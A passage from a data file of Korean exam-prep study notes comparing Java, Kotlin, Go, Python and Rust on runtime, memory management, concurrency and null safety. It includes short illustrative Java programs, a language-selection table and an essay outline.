   "① 요구사항: 지연(p99)·처리량·시작 시간·메모리 예산 ② 런타임 모델: GC 유무, JIT/AOT, 동시성 모델 ③ 안전성: 타입 시스템·null·메모리 안전 ④ 생태계·인력: 라이브러리, 채용, 기존 자산과 상호운용 ⑤ 운영: 배포 형태, 관측·진단 도구, 보안 패치 체계. \"어떤 언어가 좋다\"가 아니라 요구사항별 가중치 표로 결론을 내고 혼용(폴리글랏) 시 경계 비용을 함께 씁니다."
  ]
 ],
 "notes": "## 1. 개념: 언어 비교의 축\n- 언어 비교는 문법 취향이 아니라 **런타임 모델(GC·JIT/AOT), 동시성 모델, 타입·안전성, 배포 형태, 생태계**의 트레이드오프입니다.\n- Java \"언어\"와 JVM \"플랫폼\"을 구분: Kotlin·Scala·Clojure는 언어만 다르고 플랫폼(JIT·GC·JFR)은 공유합니다.\n| 축 | Java | Kotlin | Go | Python | Rust |\n|---|---|---|---|---|---|\n| 메모리 | 추적 GC | JVM GC | 동시 GC(비이동) | 참조 계수+순환 GC | 소유권·Drop |\n| 실행 | 바이트코드+JIT | 바이트코드+JIT | AOT 네이티브 | 인터프리터(CPython) | AOT 네이티브 |\n| 동시성 | 가상 스레드(21) | 코루틴 | 고루틴·채널 | GIL·asyncio | async·스레드, Send/Sync 검사 |\n| null | 런타임 NPE | 타입 구분(T?) | nil | None | 없음(Option) |\n| 배포 | JAR+런타임(jlink) | JAR | 단일 바이너리 | 인터프리터+패키지 | 단일 바이너리 |\n| 강점 | 엔터프라이즈·처리량 | 간결성·안드로이드 | 인프라 도구 | 데이터·AI·스크립트 | 시스템·저지연 |\n## 2. null 안전성: Java vs Kotlin vs Rust\n\n~~~java\nimport java.util.Optional;\n\npublic class Main {\n    record Address(String city) {}\n    record User(String name, Address address) {}\n    public static void main(String[] args) {\n        User u = new User(\"kim\", null);\n        // Kotlin: u.address?.city ?: \"unknown\"\n        System.out.println(Optional.ofNullable(u.address()).map(Address::city).orElse(\"unknown\"));  // → unknown\n        try { System.out.println(u.address().city()); }\n        catch (NullPointerException e) { System.out.println(e.getMessage()); }   // JEP 358 helpful NPE\n        // → Cannot invoke \"Main$Address.city()\" because the return value of \"Main$User.address()\" is null\n    }\n}\n~~~\n- Java는 null이 타입 밖에 있어 런타임 검출, Kotlin은 컴파일 검출(단 Java 경계의 플랫폼 타입은 예외), Rust는 null 자체가 없음.\n## 3. 동시성 모델: 가상 스레드 vs 코루틴 vs 고루틴\n| 구분 | Java 가상 스레드 | Kotlin 코루틴 | Go 고루틴 |\n|---|---|---|---|\n| 구현 | JVM이 스택을 힙에 저장(스택풀) | 컴파일러 상태 기계(스택리스) | 런타임 스케줄러, 증가형 스택 |\n| 함수 색칠 | 없음(블로킹 API 그대로) | suspend 전파 필요 | 없음 |\n| 통신 | BlockingQueue·구조적 동시성 | Channel·Flow | 채널(CSP) 언어 내장 |\n| 주의 | 고정(pinning)·ThreadLocal 남용 | 블로킹 호출 금지 | 고루틴 누수 |\n\n~~~java\nimport java.util.concurrent.*;\nimport java.util.concurrent.atomic.AtomicLong;\nimport java.util.stream.IntStream;\n\npublic class Main {\n    public static void main(String[] args) throws Exception {\n        AtomicLong done = new AtomicLong();                       // Go: go handle(i) × 10000\n        try (var ex = Executors.newVirtualThreadPerTaskExecutor()) {\n            IntStream.range(0, 10_000).forEach(i -> ex.submit(() -> { Thread.sleep(10); return done.incrementAndGet(); }));\n        }                                                         // close()가 전부 끝나길 기다림\n        System.out.println(\"done=\" + done.get());                // → done=10000\n        var ch = new SynchronousQueue<Integer>();                 // Go: ch := make(chan int) (버퍼 0)\n        Thread prod = Thread.ofVirtual().start(() -> {\n            try { for (int i = 1; i <= 100; i++) ch.put(i); ch.put(-1); }   // -1 = close(ch) 대용\n            catch (InterruptedException e) { Thread.currentThread().interrupt(); }\n        });\n        long sum = 0;\n        for (int v; (v = ch.take()) != -1; ) sum += v;\n        prod.join();\n        System.out.println(\"sum=\" + sum);                        // → sum=5050\n    }\n}\n~~~\n- Python은 GIL 때문에 CPU 바운드 스레드 병렬이 제한(3.13부터 실험적 free-threaded 빌드, 상세는 파이썬 노트) → 멀티프로세스·네이티브 확장으로 우회.\n## 4. 메모리 관리와 타입 표현: GC vs 소유권\n\n~~~java\nimport java.util.*;\n\npublic class Main {\n    sealed interface Shape permits Circle, Rect {}            // Rust enum·Kotlin sealed class와 같은 합 타입\n    record Circle(double r) implements Shape {}\n    record Rect(double w, double h) implements Shape {}\n    static double area(Shape s) {\n        return switch (s) {                                   // 망라성 검사(Rust match와 유사)\n            case Circle c -> Math.PI * c.r() * c.r();\n            case Rect(double w, double h) -> w * h;\n        };\n    }\n    static final List<String> LOG = new ArrayList<>();\n    record Conn(String name) implements AutoCloseable {       // Rust Drop ↔ try-with-resources\n        Conn { LOG.add(\"open \" + name); }\n        public void close() { LOG.add(\"close \" + name); }\n    }\n    public static void main(String[] args) {\n        System.out.printf(\"%.2f %.1f%n\", area(new Circle(1)), area(new Rect(2, 3)));   // → 3.14 6.0\n        try (var a = new Conn(\"db\"); var b = new Conn(\"cache\")) { LOG.add(\"use\"); }\n        System.out.println(LOG);   // → [open db, open cache, use, close cache, close db]\n    }\n}\n~~~\n- 메모리는 GC가, 파일·소켓·락은 개발자가 명시적으로 해제(Java). Rust는 둘 다 스코프로 결정적 해제. 모던 Java(record·sealed·패턴 매칭)는 함수형 언어의 데이터 모델링을 상당 부분 흡수했습니다.\n## 5. 언어 선택 기준표\n| 요구 | 유리한 선택 | 근거 |\n|---|---|---|\n| 복잡한 도메인·대규모 팀 | Java·Kotlin | 정적 타입, 생태계, 관측 도구 |\n| 쿠버네티스 오퍼레이터·CLI | Go | 단일 바이너리, 빠른 시작, client-go |\n| 데이터 분석·ML 실험 | Python | 라이브러리·노트북 생태계 |\n| 저지연·메모리 제약·시스템 | Rust | GC 없음, 결정적 해제 |\n| 기존 JVM 자산 + 간결성 | Kotlin | 100% 상호운용 |\n## 6. 실무 연결·최신 동향\n- 플랫폼 팀은 보통 폴리글랏입니다: 인프라 도구는 Go, 비즈니스 서비스는 Java·Kotlin, ML은 Python. 경계는 gRPC·OpenAPI 계약과 공통 관측(OpenTelemetry)으로 맞춥니다.\n- Java의 약점(시작·메모리)은 AOT 캐시·네이티브 이미지, 동시성 복잡도는 가상 스레드·구조적 동시성으로 메우는 중이라 \"Java는 무겁다\"는 비교는 버전을 명시해야 공정합니다.\n\n> 기술사 포인트: 비교표만 나열하지 말고 \"요구사항 → 평가 축(런타임·동시성·안전성·배포·생태계) → 가중치 → 결론\" 구조로 쓰고, Java 21+ 가상 스레드·record·sealed가 비교 결론을 어떻게 바꿨는지 짚으면 최신성이 드러납니다.",
 "sum": "Java·Kotlin은 JVM(JIT·GC·생태계)을 공유하고, Go는 단일 바이너리와 내장 고루틴, Python은 생태계와 생산성, Rust는 GC 없는 소유권 기반 메모리 안전이 강점입니다. 동시성은 가상 스레드(함수 색칠 없음)·코루틴(suspend)·고루틴(CSP), null은 런타임 NPE·타입 구분·Option으로 대비됩니다. 언어 선택은 지연·처리량·시작 시간·안전성·인력·운영 요구에 가중치를 둔 근거로 결정합니다.",
 "essay": {
  "q": "서비스 개발 언어 선택에 대하여 가. Java와 Kotlin·Go·Python·Rust의 런타임·메모리 관리·동시성 모델 비교 나. Java 가상 스레드와 Kotlin 코루틴·Go 고루틴의 차이 다. 마이크로서비스 플랫폼에서의 언어 선택 기준과 폴리글랏 운영 시 고려사항",
  "intro": "언어 선택은 문법이 아니라 런타임 모델·동시성·안전성·배포·생태계의 트레이드오프이며, 요구사항별 가중치로 근거를 제시해야 한다.",
  "body": [
   "비교표: GC(Java·Kotlin·Go) vs 참조 계수(Python) vs 소유권(Rust), JIT vs AOT vs 인터프리터, 배포 형태(JAR·단일 바이너리)",
   "동시성: 가상 스레드(스택풀·함수 색칠 없음)·코루틴(스택리스·suspend)·고루틴(CSP·증가형 스택), Python GIL",
   "안전성: null 처리(NPE·T?·Option), 메모리 안전, 대수적 데이터 타입(sealed·record vs Rust enum)",
   "선택 기준과 폴리글랏: 요구사항 가중치표, 상호운용(플랫폼 타입·@JvmStatic), gRPC 계약·OpenTelemetry 공통 관측, 인력·보안 패치"
  ],
  "concl": "단일 언어 표준화보다 도메인별 적합 언어를 허용하되, 계약·관측·빌드 파이프라인을 플랫폼이 표준화해 경계 비용을 낮추는 것이 바람직하다고 본다.",
  "kw": [
   "JVM",
   "가상 스레드",
   "코루틴",
   "고루틴",
   "GC",
   "소유권",
   "null 안전",
   "단일 바이너리",
   "폴리글랏"
  ]
 },
 "rel": [
  "md-virtual-threads",
  "lc-platform",
  "md-sealed-pattern"
 ]
}
);
